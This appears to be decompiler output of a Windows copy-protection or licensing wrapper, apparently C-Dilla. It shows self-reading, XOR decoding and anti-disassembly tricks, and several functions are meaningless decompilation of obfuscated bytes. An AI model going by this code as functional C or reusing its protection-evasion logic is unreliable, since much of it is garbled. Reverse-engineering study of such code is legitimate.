      unaff_ESI = unaff_ESI + 2;
      in_CF = false;
      *(uint *)(unaff_EBP + 0x73762ebf) = *(uint *)(unaff_EBP + 0x73762ebf) ^ (uint)unaff_EBX;
      in_OF = SCARRY4((int)extraout_ECX,1);
      param_1 = (undefined2 *)((int)extraout_ECX + 1);
      in_SF = (int)param_1 < 0;
      unaff_EBX = (uint *)CONCAT31((int3)((uint)unaff_EBX >> 8),0x50);
      *param_1 = in_ES;
      if (param_1 == (undefined2 *)0x0) {
                    // WARNING: Bad instruction - Truncating control flow here
        halt_baddata();
      }
      in_ZF = false;
    }
    if ((POPCOUNT(*(int *)((int)param_1 + 0x21498a39) - in_EAX & 0xff) & 1U) != 0) {
      param_2 = (undefined4 *)((int)param_2 + 1);
      goto code_r0x004040e2;
    }
    in((short)param_2);
    param_1 = (undefined2 *)
              CONCAT22((short)((uint)param_8 >> 0x10),
                       CONCAT11((byte)((uint)param_8 >> 8) ^ (byte)((uint)param_7 >> 8),
                                (byte)param_8));
    bVar4 = (byte)param_8 & 0x1f;
    unaff_EDI = (undefined4 *)(unaff_retaddr << bVar4 | (uint)param_7 >> 0x20 - bVar4);
    *(char *)((int)unaff_EDI + 0x6422cf2d) = *(char *)((int)unaff_EDI + 0x6422cf2d) + '\x01';
    ffree(in_ST4);
    in_EAX = param_9 & 0x16c00e38;
    param_2 = param_7;
    unaff_EBX = param_6;
    unaff_EBP = param_4;
    puVar9 = param_3;
code_r0x00404081:
    puVar1 = (uint *)((int)unaff_EBX + -0x5a9a1afb);
    _DAT_40213348 = in_EAX;
    *puVar1 = *puVar1 >> 0x17 | *puVar1 << 9;
    in_CF = false;
    in_OF = false;
    unaff_EBP = unaff_EBP ^ *(uint *)(in_EAX + 0x42);
    in_SF = (int)unaff_EBP < 0;
    in_ZF = unaff_EBP == 0;
    unaff_ESI = puVar9;
  } while( true );
}



// WARNING: Control flow encountered bad instruction data
// WARNING: Unable to track spacebase fully for stack
// WARNING: Globals starting with '_' overlap smaller symbols at the same address

uint __fastcall FUN_00406942(int param_1,undefined4 param_2)

{
  float fVar1;
  uint *puVar2;
  code *pcVar3;
  byte bVar4;
  byte bVar5;
  uint in_EAX;
  uint uVar7;
  int extraout_ECX;
  undefined2 uVar8;
  byte *unaff_EBX;
  int *unaff_EBP;
  int *unaff_ESI;
  uint *unaff_EDI;
  int *piVar9;
  char in_CF;
  char in_AF;
  bool bVar10;
  float10 in_ST0;
  float10 extraout_ST0;
  undefined8 uVar11;
  short sVar6;
  
  *unaff_EBX = *unaff_EBX >> 1 | in_CF << 7;
  uVar7 = in_EAX + 1;
  if (in_EAX < *unaff_EDI) {
                    // WARNING: Bad instruction - Truncating control flow here
    halt_baddata();
  }
  piVar9 = (int *)((int)(unaff_EDI + 1) + *unaff_ESI);
  if (param_1 != 0) {
    out(0xbf,(char)uVar7);
    pcVar3 = (code *)swi(4);
    if (SCARRY4((int)(unaff_EDI + 1),*unaff_ESI)) {
      uVar11 = (*pcVar3)();
      param_2 = (undefined4)((ulonglong)uVar11 >> 0x20);
      uVar7 = (uint)uVar11;
      param_1 = extraout_ECX;
      in_ST0 = extraout_ST0;
    }
    uVar7 = uVar7 & 0xf1cfe8c4;
    uVar8 = CONCAT11(0xdd,(char)param_2);
    bVar4 = (byte)uVar7 ^ 0xe5;
    sVar6 = (short)(char)bVar4 * (short)*(char *)((uVar7 ^ 0xe5) + 0x6e);
    bVar5 = (byte)sVar6;
    fVar1 = (float)unaff_ESI[0x6fe4347];
    puVar2 = (uint *)(piVar9 + 1);
    *piVar9 = *unaff_ESI;
    out((char)unaff_ESI[1],uVar8);
    uVar7 = CONCAT31((int3)(CONCAT22((short)(uVar7 >> 0x10),
                                     CONCAT11(((char)bVar4 < '\0') << 7 | (bVar4 == 0) << 6 |
                                              in_AF << 4 | ((POPCOUNT(bVar4) & 1U) == 0) << 2 | 2U |
                                              (char)bVar5 != sVar6,bVar5)) >> 8),bVar5) | 0x3c;
    if (param_1 != 0) {
      pcVar3 = (code *)swi(1);
      uVar7 = (*pcVar3)();
      return uVar7;
    }
    out(*(undefined4 *)((int)unaff_ESI + 5),uVar8);
    if ((bVar5 | 0x3c) == 0) {
      return (int)(short)CONCAT31((int3)(uVar7 + 0xbe358ebf >> 8),
                                  *(undefined1 *)((int)unaff_ESI + 9));
    }
    *(short *)((int)puVar2 + *unaff_EBP) = (short)ROUND(in_ST0 + (float10)fVar1);
    iRamffffffba = iRamffffffba - uVar7;
    bVar10 = iRamffffffba < 0;
    unaff_EBP[1] = CONCAT22((short)((uint)param_2 >> 0x10),uVar8);
    if (bVar10) {
                    // WARNING: Bad instruction - Truncating control flow here
      halt_baddata();
    }
    *puVar2 = uVar7;
  }
  _DAT_c10df6e5 = uVar7;
  return uVar7;
}



// WARNING: Control flow encountered bad instruction data

void __fastcall FUN_00407ac4(int *param_1)

{
  int unaff_EBX;
  undefined4 *unaff_ESI;
  undefined4 *unaff_EDI;
  byte in_CF;
  
  *unaff_EDI = *unaff_ESI;
  *param_1 = *param_1 + unaff_EBX + (uint)in_CF;
                    // WARNING: Bad instruction - Truncating control flow here
  halt_baddata();
}



void __thiscall FUN_00408770(void *this,uint *param_1)

{
  int unaff_ESI;
  
  out(0x9e,(int)this + -1);
  *param_1 = *param_1 ^ unaff_ESI + 1U;
  return;
}



// WARNING: Control flow encountered bad instruction data

void FUN_00409130(void)

{
  code *pcVar1;
  
  pcVar1 = (code *)swi(0xa2);
  (*pcVar1)();
                    // WARNING: Bad instruction - Truncating control flow here
  halt_baddata();
}



uint __cdecl FUN_0040a0a0(int param_1,int param_2)

{
  uint uVar1;
  undefined4 *puVar2;
  
  uVar1 = 0;
  if (*(uint *)(param_1 + 0x20c) != 0) {
    puVar2 = (undefined4 *)(param_1 + 0x210);
    do {
      if (*(int *)*puVar2 == param_2) {
        return uVar1;
      }
      uVar1 = uVar1 + 1;
      puVar2 = puVar2 + 1;
    } while (uVar1 < *(uint *)(param_1 + 0x20c));
  }
  return 0xfffffff;
}



uint __cdecl FUN_0040a0e0(int param_1,uint param_2,short param_3)

{
  uint uVar1;
  undefined4 *puVar2;
  
  uVar1 = 0;
  if (*(uint *)(param_1 + 0x10) != 0) {
    puVar2 = (undefined4 *)(param_1 + 0x18);
    do {
      if (*(uint *)*puVar2 == param_2) {
        return uVar1;
      }
      if ((param_3 != 0) && (((*(uint *)*puVar2 ^ param_2) & 0x3ff) == 0)) {
        return uVar1;
      }
      uVar1 = uVar1 + 1;
      puVar2 = puVar2 + 1;
    } while (uVar1 < *(uint *)(param_1 + 0x10));
  }
  return 0xfffffff;
}



undefined4 __cdecl FUN_0040a130(int param_1,uint param_2,int param_3,short param_4)

{
  int iVar1;
  uint uVar2;
  undefined4 uVar3;
  
  uVar3 = 0;
  uVar2 = FUN_0040a0e0(param_1,param_2,param_4);
  if (uVar2 != 0xfffffff) {
    iVar1 = *(int *)(param_1 + 0x18 + uVar2 * 4);
    uVar2 = FUN_0040a0a0(iVar1,param_3);
    if (uVar2 != 0xfffffff) {
      uVar3 = *(undefined4 *)(*(int *)(iVar1 + 0x210 + uVar2 * 4) + 8);
    }
  }
  return uVar3;
}



undefined4 * __cdecl FUN_0040a180(int param_1,undefined4 *param_2)

{
  char cVar1;
  undefined4 *puVar2;
  char *pcVar3;
  uint uVar4;
  uint uVar5;
  char *pcVar6;
  char *pcVar7;
  
  puVar2 = (undefined4 *)FUN_0040f650(0xc);
  if (puVar2 != (undefined4 *)0x0) {
    *puVar2 = *param_2;
    puVar2[1] = param_2[1];
    puVar2[2] = param_2[2];
    pcVar3 = (char *)FUN_0040f650(puVar2[1]);
    puVar2[2] = pcVar3;
    if (pcVar3 != (char *)0x0) {
      uVar4 = 0xffffffff;
      pcVar6 = (char *)(param_2[2] + param_1);
      do {
        pcVar7 = pcVar6;
        if (uVar4 == 0) break;
        uVar4 = uVar4 - 1;
        pcVar7 = pcVar6 + 1;
        cVar1 = *pcVar6;
        pcVar6 = pcVar7;
      } while (cVar1 != '\0');
      uVar4 = ~uVar4;
      pcVar6 = pcVar7 + -uVar4;
      for (uVar5 = uVar4 >> 2; uVar5 != 0; uVar5 = uVar5 - 1) {
        *(undefined4 *)pcVar3 = *(undefined4 *)pcVar6;
        pcVar6 = pcVar6 + 4;
        pcVar3 = pcVar3 + 4;
      }
      for (uVar4 = uVar4 & 3; uVar4 != 0; uVar4 = uVar4 - 1) {
        *pcVar3 = *pcVar6;
        pcVar6 = pcVar6 + 1;
        pcVar3 = pcVar3 + 1;
      }
      return puVar2;
    }
    FUN_0040f5e0((undefined *)puVar2);
  }
  return (undefined4 *)0x0;
}



undefined4 * __cdecl FUN_0040a200(int param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  int iVar3;
  uint uVar4;
  undefined4 *puVar5;
  
  puVar1 = (undefined4 *)FUN_0040f650(0x260);
  if (puVar1 != (undefined4 *)0x0) {
    puVar5 = param_2;
    puVar2 = puVar1;
    for (iVar3 = 0x98; iVar3 != 0; iVar3 = iVar3 + -1) {
      *puVar2 = *puVar5;
      puVar5 = puVar5 + 1;
      puVar2 = puVar2 + 1;
    }
    uVar4 = 0;
    if (param_2[0x83] != 0) {
      puVar5 = puVar1 + 0x84;
      do {
        puVar2 = FUN_0040a180(param_1,(undefined4 *)
                                      (*(int *)(((int)param_2 - (int)puVar1) + (int)puVar5) +
                                      param_1));
        *puVar5 = puVar2;
        if (puVar2 == (undefined4 *)0x0) {
          return puVar1;
        }
        uVar4 = uVar4 + 1;
        puVar5 = puVar5 + 1;
      } while (uVar4 < (uint)param_2[0x83]);
    }
  }
  return puVar1;
}



undefined4 * __cdecl FUN_0040a280(undefined4 *param_1)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  uint uVar5;
  
  puVar1 = (undefined4 *)FUN_0040f650(0x68);
  if (puVar1 != (undefined4 *)0x0) {
    puVar4 = param_1;
    puVar2 = puVar1;
    for (iVar3 = 0x1a; iVar3 != 0; iVar3 = iVar3 + -1) {
      *puVar2 = *puVar4;
      puVar4 = puVar4 + 1;
      puVar2 = puVar2 + 1;
    }
    uVar5 = 0;
    if (puVar1[4] != 0) {
      puVar4 = puVar1 + 6;
      do {
        puVar2 = FUN_0040a200((int)param_1,
                              (undefined4 *)
                              (*(int *)(((int)param_1 - (int)puVar1) + (int)puVar4) + (int)param_1))
        ;
        *puVar4 = puVar2;
        if (puVar2 == (undefined4 *)0x0) {
          return (undefined4 *)0x0;
        }
        uVar5 = uVar5 + 1;
        puVar4 = puVar4 + 1;
      } while (uVar5 < (uint)puVar1[4]);
      return puVar1;
    }
  }
  return puVar1;
}



void FUN_0040a300(void)

{
  undefined4 uVar1;
  char *pcVar2;
  
  pcVar2 = (char *)FUN_0040f650(0x68);
  if (pcVar2 != (char *)0x0) {
    *(undefined4 *)pcVar2 = s_atad_motsuc_00428174._0_4_;
    *(undefined4 *)(pcVar2 + 4) = s_atad_motsuc_00428174._4_4_;
    uVar1 = s_atad_motsuc_00428174._8_4_;
    pcVar2[0xc] = '\x01';
    pcVar2[0xd] = '\0';
    pcVar2[0xe] = '\0';
    pcVar2[0xf] = '\0';
    pcVar2[0x10] = '\0';
    pcVar2[0x11] = '\0';
    pcVar2[0x12] = '\0';
    pcVar2[0x13] = '\0';
    *(undefined4 *)(pcVar2 + 8) = uVar1;
    pcVar2[0x14] = '\0';
    pcVar2[0x15] = '\0';
    pcVar2[0x16] = '\0';
    pcVar2[0x17] = '\0';
  }
  return;
}



undefined4 * __cdecl FUN_0040a340(undefined4 *param_1)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)0x0;
  if (param_1[3] == 1) {
    puVar1 = FUN_0040a280(param_1);
  }
  return puVar1;
}



undefined4 FUN_0040a360(void)

{
  return 0x9eb;
}



undefined4 FUN_0040a380(void)

{
  return 0x39600;
}



undefined4 * FUN_0040a3a0(void)

{
  uint nNumberOfBytesToRead;
  LONG lDistanceToMove;
  DWORD DVar1;
  HANDLE hFile;
  BOOL BVar2;
  undefined4 *puVar3;
  undefined4 *lpBuffer;
  DWORD local_108;
  CHAR local_104 [260];
  
  lpBuffer = (undefined4 *)0x0;
  local_108 = 0;
  nNumberOfBytesToRead = FUN_0040a360();
  lDistanceToMove = FUN_0040a380();
  DVar1 = GetModuleFileNameA((HMODULE)0x0,local_104,0x104);
  if (DVar1 != 0) {
    hFile = CreateFileA(local_104,0x80000000,1,(LPSECURITY_ATTRIBUTES)0x0,3,0x80,(HANDLE)0x0);
    if (hFile != (HANDLE)0xffffffff) {
      SetFilePointer(hFile,lDistanceToMove,(PLONG)0x0,0);
      lpBuffer = (undefined4 *)FUN_0040f650(nNumberOfBytesToRead);
      BVar2 = ReadFile(hFile,lpBuffer,nNumberOfBytesToRead,&local_108,(LPOVERLAPPED)0x0);
      if ((BVar2 == 0) || (local_108 != nNumberOfBytesToRead)) {
        FUN_0040f5e0((undefined *)lpBuffer);
        lpBuffer = (undefined4 *)0x0;
      }
      CloseHandle(hFile);
    }
  }
  if (lpBuffer == (undefined4 *)0x0) {
    puVar3 = (undefined4 *)FUN_0040a300();
  }
  else {
    puVar3 = FUN_0040a340(lpBuffer);
  }
  FUN_0040f5e0((undefined *)lpBuffer);
  return puVar3;
}



// WARNING: Instruction at (ram,0x0040a4ec) overlaps instruction at (ram,0x0040a4eb)
// 
// WARNING: Removing unreachable block (ram,0x0040a4e0)
// WARNING: Removing unreachable block (ram,0x0040a4ee)

undefined1 * __cdecl FUN_0040a470(int param_1,int param_2,uint *param_3,undefined4 *param_4)

{
  uint *puVar1;
  int iVar2;
  undefined1 *puVar3;
  uint uVar4;
  undefined4 *puVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  bool bVar8;
  
  puVar1 = param_3;
  puVar5 = (undefined4 *)(*(int *)(param_1 + 4) + param_2);
  iVar2 = (*DAT_0042d3dc)(puVar5,param_3,4,&param_1);
  puVar3 = (undefined1 *)0x0;
  if (iVar2 != 0) {
    puVar6 = param_4;
    puVar7 = puVar5;
    for (uVar4 = (uint)puVar1 >> 2; uVar4 != 0; uVar4 = uVar4 - 1) {
      *puVar7 = *puVar6;
      puVar6 = puVar6 + 1;
      puVar7 = puVar7 + 1;
    }
    for (uVar4 = (uint)puVar1 & 3; uVar4 != 0; uVar4 = uVar4 - 1) {
      *(undefined1 *)puVar7 = *(undefined1 *)puVar6;
      puVar6 = (undefined4 *)((int)puVar6 + 1);
      puVar7 = (undefined4 *)((int)puVar7 + 1);
    }
    bVar8 = false;
    puVar3 = (undefined1 *)(*DAT_0042d3dc)(puVar5,puVar1,param_1,&param_2);
    if (bVar8) goto LAB_0040a4e5_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0040a4e5_1:
      bVar8 = true;
    }
    if (!bVar8) {
      puVar3 = &DAT_90870972;
    }
  }
  return puVar3;
}



// WARNING: Instruction at (ram,0x0040a541) overlaps instruction at (ram,0x0040a540)
// 
// WARNING: Removing unreachable block (ram,0x0040a535)
// WARNING: Removing unreachable block (ram,0x0040a543)

undefined1 * __cdecl FUN_0040a500(undefined1 *param_1,int param_2,uint param_3,undefined4 *param_4)

{
  uint uVar1;
  undefined4 *puVar2;
  bool bVar3;
  
  puVar2 = (undefined4 *)(*(int *)(param_1 + 4) + param_2);
  for (uVar1 = param_3 >> 2; uVar1 != 0; uVar1 = uVar1 - 1) {
    *param_4 = *puVar2;
    puVar2 = puVar2 + 1;
    param_4 = param_4 + 1;
  }
  for (uVar1 = param_3 & 3; uVar1 != 0; uVar1 = uVar1 - 1) {
    *(undefined1 *)param_4 = *(undefined1 *)puVar2;
    puVar2 = (undefined4 *)((int)puVar2 + 1);
    param_4 = (undefined4 *)((int)param_4 + 1);
  }
  bVar3 = false;
  while (!bVar3) {
    bVar3 = true;
  }
  if (!bVar3) {
    param_1 = &DAT_90870972;
  }
  return param_1;
}



// WARNING: Instruction at (ram,0x0040a621) overlaps instruction at (ram,0x0040a620)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0040a6e0)
// WARNING: Removing unreachable block (ram,0x0040a5ae)
// WARNING: Removing unreachable block (ram,0x0040a6d8)
// WARNING: Removing unreachable block (ram,0x0040a733)
// WARNING: Removing unreachable block (ram,0x0040a802)
// WARNING: Removing unreachable block (ram,0x0040a682)
// WARNING: Removing unreachable block (ram,0x0040a657)
// WARNING: Removing unreachable block (ram,0x0040a5b6)
// WARNING: Removing unreachable block (ram,0x0040a623)
// WARNING: Removing unreachable block (ram,0x0040a68a)
// WARNING: Removing unreachable block (ram,0x0040a741)
// WARNING: Removing unreachable block (ram,0x0040a770)
// WARNING: Removing unreachable block (ram,0x0040a6b0)
// WARNING: Removing unreachable block (ram,0x0040a6a8)
// WARNING: Removing unreachable block (ram,0x0040a762)
// WARNING: Removing unreachable block (ram,0x0040a60e)
// WARNING: Removing unreachable block (ram,0x0040a606)
// WARNING: Removing unreachable block (ram,0x0040a615)
// WARNING: Removing unreachable block (ram,0x0040a61a)
// WARNING: Removing unreachable block (ram,0x0040a620)
// WARNING: Type propagation algorithm not settling

uint * __cdecl FUN_0040a550(undefined4 param_1,undefined4 param_2,byte *param_3)

{
  byte *pbVar1;
  byte bVar2;
  code *pcVar3;
  bool bVar4;
  byte bVar5;
  DWORD DVar6;
  undefined3 extraout_var;
  uint *puVar7;
  uint *extraout_ECX;
  uint *unaff_EBX;
  uint unaff_ESI;
  uint *puVar8;
  bool bVar9;
  byte abStackY_1011 [4061];
  undefined4 uStackY_34;
  
  FUN_0040ff40();
  bVar9 = false;
  DVar6 = FUN_0041ab50(&param_1,1,0,(undefined4 *)&stack0xfffffff0,(uint *)&stack0xfffffff8,
                       (uint *)&stack0xfffffff4);
  pbVar1 = param_3;
  puVar7 = (uint *)0x0;
  if (DVar6 != 0) {
    do {
      bVar4 = FUN_0041ae50(&param_1,DVar6,pbVar1);
      puVar7 = (uint *)CONCAT31(extraout_var,bVar4);
      if (puVar7 != (uint *)0x0) {
        bVar9 = true;
        goto LAB_0040a5ff;
      }
      DVar6 = FUN_0041ab50(&param_1,1,DVar6 + 0x28,(undefined4 *)&stack0xfffffff0,
                           (uint *)&stack0xfffffff8,(uint *)&stack0xfffffff4);
    } while (DVar6 != 0);
    puVar7 = (uint *)0x0;
  }
LAB_0040a5ff:
  if (!bVar9) {
    return puVar7;
  }
  while (unaff_EBX != (uint *)0x0) {
    puVar8 = unaff_EBX;
    if ((uint *)0xfff < unaff_EBX) {
      puVar8 = (uint *)0x1000;
    }
    FUN_0040a500((undefined1 *)&param_1,unaff_ESI,(uint)puVar8,
                 (undefined4 *)((int)abStackY_1011 + 1));
    bVar5 = abStackY_1011[1];
    if ((undefined1 *)0xffffffef < &stack0xffffffe0) goto LAB_0040a679_1;
    bVar9 = false;
    while (!bVar9) {
LAB_0040a679_1:
      bVar9 = true;
    }
    abStackY_1011[1] = abStackY_1011[1] ^ 0x43;
    bVar5 = bVar5 ^ 0x56;
    puVar7 = (uint *)0x1;
    if ((uint *)0x1 < puVar8) {
      do {
        *(byte *)((int)abStackY_1011 + 1U + (int)puVar7) =
             *(byte *)((int)abStackY_1011 + 1U + (int)puVar7) ^ abStackY_1011[(int)puVar7];
        bVar9 = false;
                    // WARNING: Bad instruction - Truncating control flow here
        while (!bVar9) {
          bVar9 = true;
        }
        if (!bVar9) {
          bVar5 = 0x72;
        }
        pbVar1 = (byte *)((int)abStackY_1011 + 1U + (int)puVar7);
        bVar2 = *pbVar1;
        *pbVar1 = *pbVar1 + bVar5;
        if (CARRY1(bVar2,bVar5)) goto LAB_0040a767_1;
        bVar9 = false;
        while (!bVar9) {
LAB_0040a767_1:
          bVar9 = true;
        }
        if (!bVar9) {
          bVar5 = 0x72;
        }
        pbVar1 = (byte *)((int)abStackY_1011 + 1U + (int)puVar7);
        bVar9 = CARRY1(bVar5,*pbVar1);
        bVar5 = bVar5 + *pbVar1;
        if (bVar9 && !bVar9) {
          pcVar3 = (code *)swi(0x20);
          bVar5 = (*pcVar3)();
          puVar7 = extraout_ECX;
        }
        puVar7 = (uint *)((int)puVar7 + 1);
      } while (puVar7 < puVar8);
    }
    uStackY_34 = 0x40a7c6;
    puVar7 = (uint *)FUN_0040a470((int)&param_1,unaff_ESI,puVar8,
                                  (undefined4 *)((int)abStackY_1011 + 1));
    bVar9 = puVar8 <= unaff_EBX;
    unaff_EBX = (uint *)((int)unaff_EBX - (int)puVar8);
    if (!bVar9 && bVar9) {
      pcVar3 = (code *)swi(0x20);
      puVar7 = (uint *)(*pcVar3)();
    }
    bVar9 = CARRY4(unaff_ESI,(uint)puVar8);
    unaff_ESI = unaff_ESI + (int)puVar8;
    if (bVar9) goto LAB_0040a7f9_1;
    bVar9 = false;
    while (!bVar9) {
LAB_0040a7f9_1:
      bVar9 = true;
    }
    if (!bVar9) {
      puVar7 = (uint *)&DAT_90870972;
    }
  }
  return puVar7;
}



// WARNING: Instruction at (ram,0x0040b0ca) overlaps instruction at (ram,0x0040b0c9)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0040aace)
// WARNING: Removing unreachable block (ram,0x0040a9aa)
// WARNING: Removing unreachable block (ram,0x0040a9a2)
// WARNING: Removing unreachable block (ram,0x0040aac6)
// WARNING: Removing unreachable block (ram,0x0040ad42)
// WARNING: Removing unreachable block (ram,0x0040b0cc)
// WARNING: Removing unreachable block (ram,0x0040b0a4)
// WARNING: Removing unreachable block (ram,0x0040aee7)
// WARNING: Removing unreachable block (ram,0x0040aebf)
// WARNING: Removing unreachable block (ram,0x0040ae4d)
// WARNING: Removing unreachable block (ram,0x0040ada7)
// WARNING: Removing unreachable block (ram,0x0040ad7f)
// WARNING: Removing unreachable block (ram,0x0040ad6a)
// WARNING: Removing unreachable block (ram,0x0040ac4e)
// WARNING: Removing unreachable block (ram,0x0040ad02)
// WARNING: Removing unreachable block (ram,0x0040acda)
// WARNING: Removing unreachable block (ram,0x0040ac26)
// WARNING: Removing unreachable block (ram,0x0040abc2)
// WARNING: Removing unreachable block (ram,0x0040ab89)
// WARNING: Removing unreachable block (ram,0x0040aafd)
// WARNING: Removing unreachable block (ram,0x0040aae0)
// WARNING: Removing unreachable block (ram,0x0040aada)
// WARNING: Removing unreachable block (ram,0x0040aad5)
// WARNING: Removing unreachable block (ram,0x0040aa63)
// WARNING: Removing unreachable block (ram,0x0040a9d2)
// WARNING: Removing unreachable block (ram,0x0040a95a)
// WARNING: Removing unreachable block (ram,0x0040a94c)
// WARNING: Removing unreachable block (ram,0x0040a9cf)
// WARNING: Removing unreachable block (ram,0x0040aa49)
// WARNING: Removing unreachable block (ram,0x0040aa71)
// WARNING: Removing unreachable block (ram,0x0040aae3)
// WARNING: Removing unreachable block (ram,0x0040ab0b)
// WARNING: Removing unreachable block (ram,0x0040ac18)
// WARNING: Removing unreachable block (ram,0x0040ac40)
// WARNING: Removing unreachable block (ram,0x0040accc)
// WARNING: Removing unreachable block (ram,0x0040acf4)
// WARNING: Removing unreachable block (ram,0x0040ab97)
// WARNING: Removing unreachable block (ram,0x0040ad67)
// WARNING: Removing unreachable block (ram,0x0040ad71)
// WARNING: Removing unreachable block (ram,0x0040ad99)
// WARNING: Removing unreachable block (ram,0x0040ae33)
// WARNING: Removing unreachable block (ram,0x0040ae5b)
// WARNING: Removing unreachable block (ram,0x0040aed9)
// WARNING: Removing unreachable block (ram,0x0040af66)
// WARNING: Removing unreachable block (ram,0x0040b040)
// WARNING: Removing unreachable block (ram,0x0040b0be)
// WARNING: Removing unreachable block (ram,0x0040af73)
// WARNING: Removing unreachable block (ram,0x0040ae25)
// WARNING: Removing unreachable block (ram,0x0040ac75)
// WARNING: Removing unreachable block (ram,0x0040ad76)
// WARNING: Removing unreachable block (ram,0x0040b096)
// WARNING: Heritage AFTER dead removal. Example location: s0xfffffff0 : 0x0040af9e
// WARNING: Removing unreachable block (ram,0x0040b067)
// WARNING: Removing unreachable block (ram,0x0040ae82)
// WARNING: Removing unreachable block (ram,0x0040ad7c)
// WARNING: Removing unreachable block (ram,0x0040ac9a)
// WARNING: Removing unreachable block (ram,0x0040ab32)
// WARNING: Removing unreachable block (ram,0x0040aa98)
// WARNING: Removing unreachable block (ram,0x0040ab02)
// WARNING: Removing unreachable block (ram,0x0040abe9)
// WARNING: Removing unreachable block (ram,0x0040ac9d)
// WARNING: Removing unreachable block (ram,0x0040adce)
// WARNING: Removing unreachable block (ram,0x0040af0e)
// WARNING: Removing unreachable block (ram,0x0040b0f3)
// WARNING: Removing unreachable block (ram,0x0040b118)
// WARNING: Removing unreachable block (ram,0x0040b08c)
// WARNING: Removing unreachable block (ram,0x0040af33)
// WARNING: Removing unreachable block (ram,0x0040aea7)
// WARNING: Removing unreachable block (ram,0x0040adf3)
// WARNING: Removing unreachable block (ram,0x0040acd1)
// WARNING: Removing unreachable block (ram,0x0040ac0e)
// WARNING: Removing unreachable block (ram,0x0040ab57)
// WARNING: Removing unreachable block (ram,0x0040ab08)
// WARNING: Removing unreachable block (ram,0x0040ab5a)
// WARNING: Removing unreachable block (ram,0x0040ac11)
// WARNING: Removing unreachable block (ram,0x0040ada4)
// WARNING: Removing unreachable block (ram,0x0040adf6)
// WARNING: Removing unreachable block (ram,0x0040aeaa)
// WARNING: Removing unreachable block (ram,0x0040af36)
// WARNING: Removing unreachable block (ram,0x0040b08f)
// WARNING: Removing unreachable block (ram,0x0040b11b)
// WARNING: Removing unreachable block (ram,0x0040aeb6)
// WARNING: Removing unreachable block (ram,0x0040aeb1)
// WARNING: Removing unreachable block (ram,0x0040af6a)
// WARNING: Removing unreachable block (ram,0x0040acd7)
// WARNING: Removing unreachable block (ram,0x0040ac1d)
// WARNING: Removing unreachable block (ram,0x0040acf9)
// WARNING: Removing unreachable block (ram,0x0040ae2a)
// WARNING: Removing unreachable block (ram,0x0040b09b)
// WARNING: Removing unreachable block (ram,0x0040af70)
// WARNING: Removing unreachable block (ram,0x0040aebc)
// WARNING: Removing unreachable block (ram,0x0040ae30)
// WARNING: Removing unreachable block (ram,0x0040acff)
// WARNING: Removing unreachable block (ram,0x0040ac23)
// WARNING: Removing unreachable block (ram,0x0040ab8e)
// WARNING: Removing unreachable block (ram,0x0040b0a1)
// WARNING: Removing unreachable block (ram,0x0040aee4)
// WARNING: Removing unreachable block (ram,0x0040ac4b)
// WARNING: Removing unreachable block (ram,0x0040ab94)
// WARNING: Removing unreachable block (ram,0x0040b0c9)
// WARNING: Removing unreachable block (ram,0x0040ae58)
// WARNING: Globals starting with '_' overlap smaller symbols at the same address
// WARNING: Restarted to delay deadcode elimination for space: stack

int FUN_0040a820(undefined *param_1)

{
  undefined *puVar1;
  UINT UVar2;
  char *pcVar3;
  undefined4 uVar4;
  uint uVar5;
  undefined3 extraout_var;
  int iVar6;
  char extraout_CL;
  undefined2 extraout_CX;
  int *extraout_ECX;
  undefined4 extraout_EDX;
  undefined4 extraout_EDX_00;
  undefined4 extraout_EDX_01;
  bool bVar7;
  undefined1 uVar8;
  uint in_stack_00000008;
  undefined4 *in_stack_0000000c;
  undefined2 *in_stack_00000010;
  _OSVERSIONINFOA local_a4;
  undefined4 *local_10;
  undefined *local_c;
  uint local_8;
  
  puVar1 = param_1;
  local_8 = 0x18;
  local_10 = (undefined4 *)0x0;
  local_c = param_1;
  FUN_0040bf40(0x67);
  UVar2 = GetProfileIntA(s_C_DILLA_0042856c,s_INTERACTIVE_0042867c,0);
  _DAT_004282d4 = (ushort)(UVar2 != 99);
  _DAT_0042cf40 = FUN_0040fe10((int *)0x0);
  FUN_0040b730();
  pcVar3 = FUN_0041b3c0(&DAT_004282d8);
  FUN_0040b740(pcVar3);
  pcVar3 = FUN_0041b3c0(&DAT_004282e8);
  FUN_0040b740(pcVar3);
  pcVar3 = FUN_0041b3c0(&DAT_004282f8);
  FUN_0040b740(pcVar3);
  FUN_0040b7b0(&DAT_0042dda0);
  FUN_0040b580(&DAT_0042dda0);
  param_1 = (undefined *)0x64;
  uVar4 = FUN_0041ece0(0xfa,&DAT_0042dda0,(int *)&param_1);
  FUN_0040b710();
  _DAT_0042cf48 = FUN_0040a3a0();
  FUN_0040b420(_DAT_0042cf48);
  if ((((short)uVar4 == 0) || (bVar7 = param_1 < (undefined *)0x64, param_1 != (undefined *)0x64))
     && (bVar7 = param_1 < (undefined *)0x67, param_1 == (undefined *)0x67)) {
    FUN_0040b480((LPCSTR)0xb,(LPCSTR)0xa,0x10);
    return 0;
  }
  if (bVar7) goto LAB_0040a951_1;
  bVar7 = false;
  while (!bVar7) {
LAB_0040a951_1:
    bVar7 = true;
  }
  uVar5 = FUN_0041ee30(extraout_CL,extraout_EDX,&local_8);
  if ((short)uVar5 == 0) {
    local_a4.dwOSVersionInfoSize = 0x94;
    GetVersionExA(&local_a4);
    bVar7 = false;
    if (local_a4.dwPlatformId == 0) {
      FUN_0040b480((LPCSTR)0x3,(LPCSTR)0x8,0x10);
      return -1;
    }
    while (!bVar7) {
      bVar7 = true;
    }
    if (bVar7) goto LAB_0040aa68_1;
    bVar7 = false;
    while (!bVar7) {
LAB_0040aa68_1:
      bVar7 = true;
    }
    bVar7 = FUN_0041b348();
    if ((short)CONCAT31(extraout_var,bVar7) == 0) {
      bVar7 = false;
      while (!bVar7) {
        bVar7 = true;
      }
      iVar6 = -1;
      uVar8 = true;
    }
    else {
      FUN_0041e049(extraout_CX,extraout_EDX_00);
      FUN_0040bae0((char *)&local_10,1);
      FUN_00406942((int)local_10,extraout_EDX_01);
      FUN_00407ac4(extraout_ECX);
      iVar6 = FUN_00404090(in_stack_00000010,in_stack_0000000c,puVar1,in_stack_00000008,
